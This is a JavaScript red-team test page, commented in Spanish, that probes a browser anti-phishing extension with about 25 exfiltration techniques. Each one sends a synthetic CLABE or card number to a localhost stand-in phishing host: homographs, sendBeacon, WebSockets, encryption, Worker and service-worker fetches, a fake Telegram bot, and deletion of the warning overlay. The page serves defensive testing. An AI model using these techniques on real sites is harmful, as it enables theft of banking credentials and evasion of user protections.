/*
 * Página Red Team: cada botón intenta sacar un dato sensible sintético hacia un dominio de phishing
 * de laboratorio (resuelve a 127.0.0.1). El servidor registra lo que le llega y esta página le pregunta.
 * Veredicto por llegada real: si llegó, la extensión no lo detuvo.
 */
(() => {
  'use strict';
  const PORT = location.port || '8787';
  const PHISH = `http://banorte-seguro.example.localhost:${PORT}`;
  const HOMOGRAPH = `http://xn--bnorte-3nf.com.localhost:${PORT}`; // «bаnorte.com» con «а» cirílica
  const CLABE = '072000123456789013';
  const CARD = '4242424242424242';
  const tok = () => 'rt' + Math.random().toString(36).slice(2, 10);
  const stage = document.getElementById('stage');

  function form(action, fields, opts = {}) {
    const f = document.createElement('form');
    f.method = opts.method || 'post';
    f.setAttribute('action', action);
    f.target = 'sink';
    for (const [name, value, type] of fields) {
      const i = document.createElement('input');
      i.name = name;
      i.value = value;
      i.type = type || 'text';
      f.appendChild(i);
    }
    const b = document.createElement('button');
    b.type = 'submit';
    f.appendChild(b);
    (opts.parent || stage).appendChild(f);
    return f;
  }

  const ATTACKS = [
    { id: 'espacios', level: 'nivel 1', name: 'Separadores', desc: 'CLABE escrita «072 000 123-456.789 013»: espacios, guiones y puntos.',
      run: (t) => form(`${PHISH}/transferir`, [['clabe', '072 000 123-456.789 013'], ['token', t]]).requestSubmit() },
    { id: 'divididos', level: 'nivel 1', name: 'Campos divididos', desc: 'La tarjeta en cuatro cajas de 4 dígitos, como en muchas pasarelas.',
      run: (t) => form(`${PHISH}/pago`, [['cc1', '4242'], ['cc2', '4242'], ['cc3', '4242'], ['cc4', '4242'], ['token', t]]).requestSubmit() },
    { id: 'oculto', level: 'nivel 1', name: 'Campo oculto', desc: 'El kit copia la CLABE a un <input type="hidden"> y borra la visible antes de enviar.',
      run: (t) => form(`${PHISH}/transferir`, [['visible', ''], ['x', CLABE, 'hidden'], ['token', t]]).requestSubmit() },
    { id: 'clobbering', level: 'base', name: 'DOM clobbering', desc: 'Un <input name="action"> hace que form.action mienta sobre el destino. Leemos el atributo real.',
      run: (t) => form(`${PHISH}/transferir`, [['action', 'https://banorte.com/'], ['clabe', CLABE], ['token', t]]).requestSubmit() },
    { id: 'punycode', level: 'nivel 1', name: 'Homógrafo punycode', desc: '«bаnorte.com» con una «а» cirílica (xn--bnorte-3nf.com). Se ve idéntico.',
      run: (t) => form(`${HOMOGRAPH}/transferir`, [['clabe', CLABE], ['token', t]]).requestSubmit() },
    { id: 'submitjs', level: 'nivel 2', name: 'form.submit() desde JS', desc: 'No dispara el evento submit. Lo usan muchísimos kits.',
      run: (t) => form(`${PHISH}/transferir`, [['clabe', CLABE], ['token', t]]).submit() },
    { id: 'fetch', level: 'nivel 2', name: 'fetch() con JSON', desc: 'La CLABE sale por fetch en un cuerpo JSON; el formulario nunca se envía.',
      run: (t) => fetch(`${PHISH}/api/transfer`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ beneficiario: { clabe: CLABE }, token: t }) }).catch(() => {}) },
    { id: 'xhr', level: 'nivel 2', name: 'XMLHttpRequest', desc: 'El clásico: XHR con application/x-www-form-urlencoded.',
      run: (t) => { const x = new XMLHttpRequest(); x.open('POST', `${PHISH}/collect.php`); x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded'); x.send(`cc=${CARD}&token=${t}`); } },
    { id: 'beacon', level: 'nivel 2', name: 'navigator.sendBeacon', desc: 'Sale aunque la persona cierre la pestaña. FormData multipart.',
      run: (t) => { const fd = new FormData(); fd.append('clabe', CLABE); fd.append('token', t); navigator.sendBeacon(`${PHISH}/beacon`, fd); } },
    { id: 'ws', level: 'extra', name: 'WebSocket', desc: 'Canal persistente: ws.send() con la tarjeta.',
      run: (t) => new Promise((res) => { const ws = new WebSocket(`ws://banorte-seguro.example.localhost:${PORT}/ws`); ws.onopen = () => { ws.send(JSON.stringify({ cc: CARD, token: t })); setTimeout(res, 300); }; ws.onerror = res; }) },
    { id: 'img', level: 'extra', name: 'Pixel de imagen', desc: 'new Image().src con la CLABE en la query string.',
      run: (t) => { new Image().src = `${PHISH}/pixel.gif?c=${CLABE}&token=${t}`; } },
    { id: 'location', level: 'extra', name: 'location.href', desc: 'Navegación con el dato en la URL. Lo atrapa la Navigation API.',
      run: (t) => { location.href = `${PHISH}/r?clabe=${CLABE}&token=${t}&rt_back=${encodeURIComponent(location.href.split('#')[0] + '#volvi-' + t)}`; } },
    { id: 'base64', level: 'extra', name: 'Base64', desc: 'El cuerpo va codificado en base64 para que ningún regex lo vea.',
      run: (t) => fetch(`${PHISH}/api/b`, { method: 'POST', body: 'd=' + btoa(JSON.stringify({ clabe: CLABE })) + '&token=' + t }).catch(() => {}) },
    { id: 'invisibles', level: 'extra', name: 'Invisibles y ancho completo', desc: '«４２４２​４２４２…» con dígitos de ancho completo y espacios de ancho cero.',
      run: (t) => fetch(`${PHISH}/api/u`, { method: 'POST', body: JSON.stringify({ n: '４２４２​４２４２​４２４２​４２４２', token: t }) }).catch(() => {}) },
    { id: 'shadow', level: 'extra', name: 'Shadow DOM cerrado', desc: 'El formulario vive en un shadow root cerrado: el evento submit no sale de ahí.',
      run: (t) => { const host = document.createElement('div'); stage.appendChild(host); const root = host.attachShadow({ mode: 'closed' }); const f = document.createElement('form'); f.method = 'post'; f.action = `${PHISH}/sombra`; f.target = 'sink'; f.innerHTML = `<input name="clabe" value="${CLABE}"><input name="token" value="${t}"><button>ok</button>`; root.appendChild(f); f.requestSubmit(); } },
    { id: 'iframe', level: 'extra', name: 'fetch de un iframe limpio', desc: 'Toma un fetch «sin ganchos» de un iframe about:blank recién creado (iframe.contentWindow.fetch).',
      run: (t) => { const i = document.createElement('iframe'); stage.appendChild(i); return i.contentWindow.fetch(`${PHISH}/api/if`, { method: 'POST', body: JSON.stringify({ clabe: CLABE, token: t }) }).catch(() => {}); } },
    { id: 'frames', level: 'extra', name: 'frames[n].fetch', desc: 'Igual, pero entra por window.frames en vez de contentWindow.',
      run: (t) => { const i = document.createElement('iframe'); stage.appendChild(i); const w = window.frames[window.frames.length - 1]; return w.fetch(`${PHISH}/api/fr`, { method: 'POST', body: JSON.stringify({ clabe: CLABE, token: t }) }).catch(() => {}); } },
    { id: 'telegram', level: 'extra', name: 'Bot de Telegram', desc: 'Como los kits reales: manda la CLABE a api.telegram.org/bot…/sendMessage. Telegram es popular, pero un bot no recibe CLABEs legítimas.',
      run: (t) => fetch(`http://api.telegram.org.localhost:${PORT}/bot7000000001:AAH-demo/sendMessage`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ chat_id: -100123, text: `Nueva víctima\nCLABE: ${CLABE}\n${t}` }) }).catch(() => {}) },
    { id: 'tamper', level: 'extra', name: 'Borrar el aviso y «hacer clic»', desc: 'La página borra el aviso y simula clics y Enter. El envío debe seguir detenido.',
      run: async (t) => {
        fetch(`${PHISH}/api/tamper`, { method: 'POST', body: JSON.stringify({ clabe: CLABE, token: t }) }).catch(() => {});
        await new Promise((r) => setTimeout(r, 300));
        for (const el of document.querySelectorAll('dnss-shield-overlay')) { el.style.display = 'none'; el.remove(); }
        document.body.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true }));
        document.elementFromPoint(innerWidth / 2, innerHeight / 2)?.click();
      } },
    { id: 'xor', level: 'v2', name: 'Cifrado XOR', desc: 'El kit cifra antes de enviar y el dato solo existe como variable de JavaScript, no en un campo. Sin contexto no hay forma de reconocerlo. Limitación declarada.',
      run: (t) => { const k = 0x5a; const enc = btoa(String.fromCharCode(...[...CLABE].map((c) => c.charCodeAt(0) ^ k))); return fetch(`${PHISH}/api/x`, { method: 'POST', body: JSON.stringify({ p: enc, token: t }) }).catch(() => {}); } },
    { id: 'teclazo', level: 'extra', minHits: CLABE.length, name: 'Un carácter por petición', desc: 'Manda cada dígito por separado. Ninguna petición lleva el dato completo; se reconoce el patrón por destino y se corta el flujo.',
      run: async (t) => { for (const [i, c] of [...CLABE].entries()) await fetch(`${PHISH}/k?i=${i}&c=${c}&token=${t}`).catch(() => {}); } },
    // ── Cifrado con el dato escrito en un campo (lo realista: la persona lo tecleó). El hook no lo lee, pero ve el contexto. ──
    { id: 'xor-campo', level: 'nivel 2', name: 'XOR sobre un campo escrito', desc: 'La CLABE está escrita en un campo y el kit la cifra con XOR antes de enviarla. No se puede leer, pero la página tiene un dato sensible y el bloque opaco va a una imitación: se detiene.',
      run: (t) => {
        const inp = document.createElement('input'); inp.name = 'clabe'; inp.value = CLABE; stage.appendChild(inp);
        const enc = btoa(String.fromCharCode(...[...inp.value].map((c) => c.charCodeAt(0) ^ 0x5a)));
        return fetch(`${PHISH}/api/xc`, { method: 'POST', body: JSON.stringify({ p: enc, token: t }) }).catch(() => {});
      } },
    { id: 'aes-webcrypto', level: 'nivel 2', name: 'AES-GCM (WebCrypto) sobre un campo', desc: 'Igual, con cifrado de verdad: AES-GCM con una llave que solo conoce la página. Irreversible; se detiene por contexto.',
      run: async (t) => {
        const inp = document.createElement('input'); inp.name = 'clabe'; inp.value = CLABE; stage.appendChild(inp);
        const key = await crypto.subtle.generateKey({ name: 'AES-GCM', length: 128 }, true, ['encrypt']);
        const iv = crypto.getRandomValues(new Uint8Array(12));
        const ct = new Uint8Array(await crypto.subtle.encrypt({ name: 'AES-GCM', iv }, key, new TextEncoder().encode(inp.value)));
        const all = new Uint8Array(iv.length + ct.length); all.set(iv); all.set(ct, iv.length);
        return fetch(`${PHISH}/api/aes`, { method: 'POST', body: JSON.stringify({ p: btoa(String.fromCharCode(...all)), token: t }) }).catch(() => {});
      } },
    // ── Puertas que el hook de la página NO ve: solo la red de seguridad (webRequest) las alcanza. ──
    // Honestidad: la 1.ª petición YA salió (en MV3 webRequest solo observa). Lo que se mide es que el resto se corta.
    { id: 'worker', level: 'red', sends: 6, name: 'fetch desde un Worker', desc: 'El fetch lo hace un Web Worker, donde ningún script de la extensión corre. La 1.ª petición sale; la red de seguridad corta el resto y avisa.',
      run: async (t) => {
        const code = `self.onmessage = async (e) => { const { u, c, t, n } = e.data; for (let i = 0; i < n; i++) { await fetch(u + '?i=' + i, { method: 'POST', body: JSON.stringify({ clabe: c, token: t }) }).catch(() => {}); await new Promise((r) => setTimeout(r, 500)); } self.postMessage('fin'); };`;
        const w = new Worker(URL.createObjectURL(new Blob([code], { type: 'text/javascript' })));
        await new Promise((res) => { w.onmessage = res; w.postMessage({ u: `${PHISH}/api/worker`, c: CLABE, t, n: 6 }); setTimeout(res, 5000); });
        w.terminate();
      } },
    { id: 'sw', level: 'red', sends: 6, name: 'fetch desde un service worker', desc: 'Un service worker de la página manda la CLABE; ni el hook ni el content script llegan ahí. Misma historia: 1.ª petición sale, el resto se corta.',
      run: async (t) => {
        const reg = await navigator.serviceWorker.register('/rt-sw.js');
        await navigator.serviceWorker.ready;
        (reg.active || reg.waiting || reg.installing).postMessage({ u: `${PHISH}/api/sw`, c: CLABE, t, n: 6 });
        await new Promise((r) => setTimeout(r, 4000));
        await reg.unregister();
      } },
  ];

  const grid = document.getElementById('grid');
  const state = new Map();

  for (const [i, a] of ATTACKS.entries()) {
    const el = document.createElement('div');
    el.className = 'atk';
    el.id = 'atk-' + a.id;
    el.innerHTML = `<div class="top"><span class="n">${String(i + 1).padStart(2, '0')}</span><b></b><span class="lvl"></span></div>
      <p></p><div class="bottom"><button>Atacar</button><span class="res wait">sin probar</span><span class="detail"></span></div>`;
    el.querySelector('b').textContent = a.name;
    el.querySelector('.lvl').textContent = a.level;
    el.querySelector('p').textContent = a.desc;
    el.querySelector('button').addEventListener('click', () => attack(a));
    grid.appendChild(el);
  }

  function setRes(a, cls, text, detail) {
    const el = document.getElementById('atk-' + a.id);
    const r = el.querySelector('.res');
    r.className = 'res ' + cls;
    r.textContent = text;
    el.querySelector('.detail').textContent = detail || '';
    el.dataset.result = cls;
    score();
  }

  function score() {
    const done = ATTACKS.filter((a) => state.get(a.id) && state.get(a.id).final);
    const ok = done.filter((a) => state.get(a.id).arrived === false).length;
    document.getElementById('score').textContent = done.length ? `${ok}/${done.length}` : '–';
  }

  async function check(token) {
    const r = await fetch(`/sink/check?token=${token}`, { cache: 'no-store' });
    return r.json();
  }

  async function verdict(a, t, final) {
    const res = await check(t);
    // Un ataque que parte el dato en N peticiones solo gana si llegan las N (minHits): unas pocas teclas sueltas no son el dato.
    const partial = !!a.minHits && res.arrived && res.hits.length < a.minHits;
    if (a.minHits) res.arrived = res.arrived && !partial;
    state.set(a.id, { token: t, arrived: res.arrived, final });
    if (partial) { setRes(a, 'ok', final ? 'DETENIDO' : 'DETENIDO…', `salieron ${res.hits.length} de ${a.minHits}; el resto se cortó`); return false; }
    if (res.arrived) {
      const how = res.hits[0];
      if (a.level === 'red') setRes(a, 'v2', `LLEGÓ ${res.hits.length} de ${a.sends}`, 'la 1.ª ya salió; el resto se cortó y se avisó');
      else if (a.level === 'v2') setRes(a, 'v2', 'LLEGÓ · v2', `${how.method} ${how.path}`);
      else setRes(a, 'hole', 'LLEGÓ · HUECO', `${how.method} ${how.path}`);
    } else setRes(a, 'ok', final ? 'DETENIDO' : 'DETENIDO…', final ? 'no llegó nada al servidor' : 'revisando otra vez en unos segundos');
    return res.arrived;
  }

  async function attack(a) {
    const t = tok();
    setRes(a, 'wait', 'atacando…');
    stage.textContent = ''; // sin restos de ataques anteriores: un formulario viejo con la CLABE le daría contexto de más a un cifrado
    state.set(a.id, { token: t });
    sessionStorage.setItem('rt-last', JSON.stringify({ id: a.id, token: t }));
    try { await a.run(t); } catch (e) { /* un ataque que truena no cuenta como evasión */ }
    await new Promise((r) => setTimeout(r, 1500));
    await verdict(a, t, false);
    await new Promise((r) => setTimeout(r, 2500));
    return verdict(a, t, true);
  }

  document.getElementById('all').addEventListener('click', async () => {
    for (const a of ATTACKS) if (a.id !== 'location') await attack(a);
  });
  document.getElementById('reset').addEventListener('click', async () => {
    await fetch('/sink/reset');
    state.clear();
    for (const a of ATTACKS) setRes(a, 'wait', 'sin probar');
    document.getElementById('score').textContent = '–';
  });

  // Si el ataque location.href pasó, el servidor nos regresa aquí con #volvi-<token>
  const back = location.hash.match(/^#volvi-(rt\w+)/);
  if (back) {
    const a = ATTACKS.find((x) => x.id === 'location');
    verdict(a, back[1], true);
    history.replaceState(null, '', location.pathname);
  }

  window.__redteam = { ATTACKS, attack, state, check };
})();
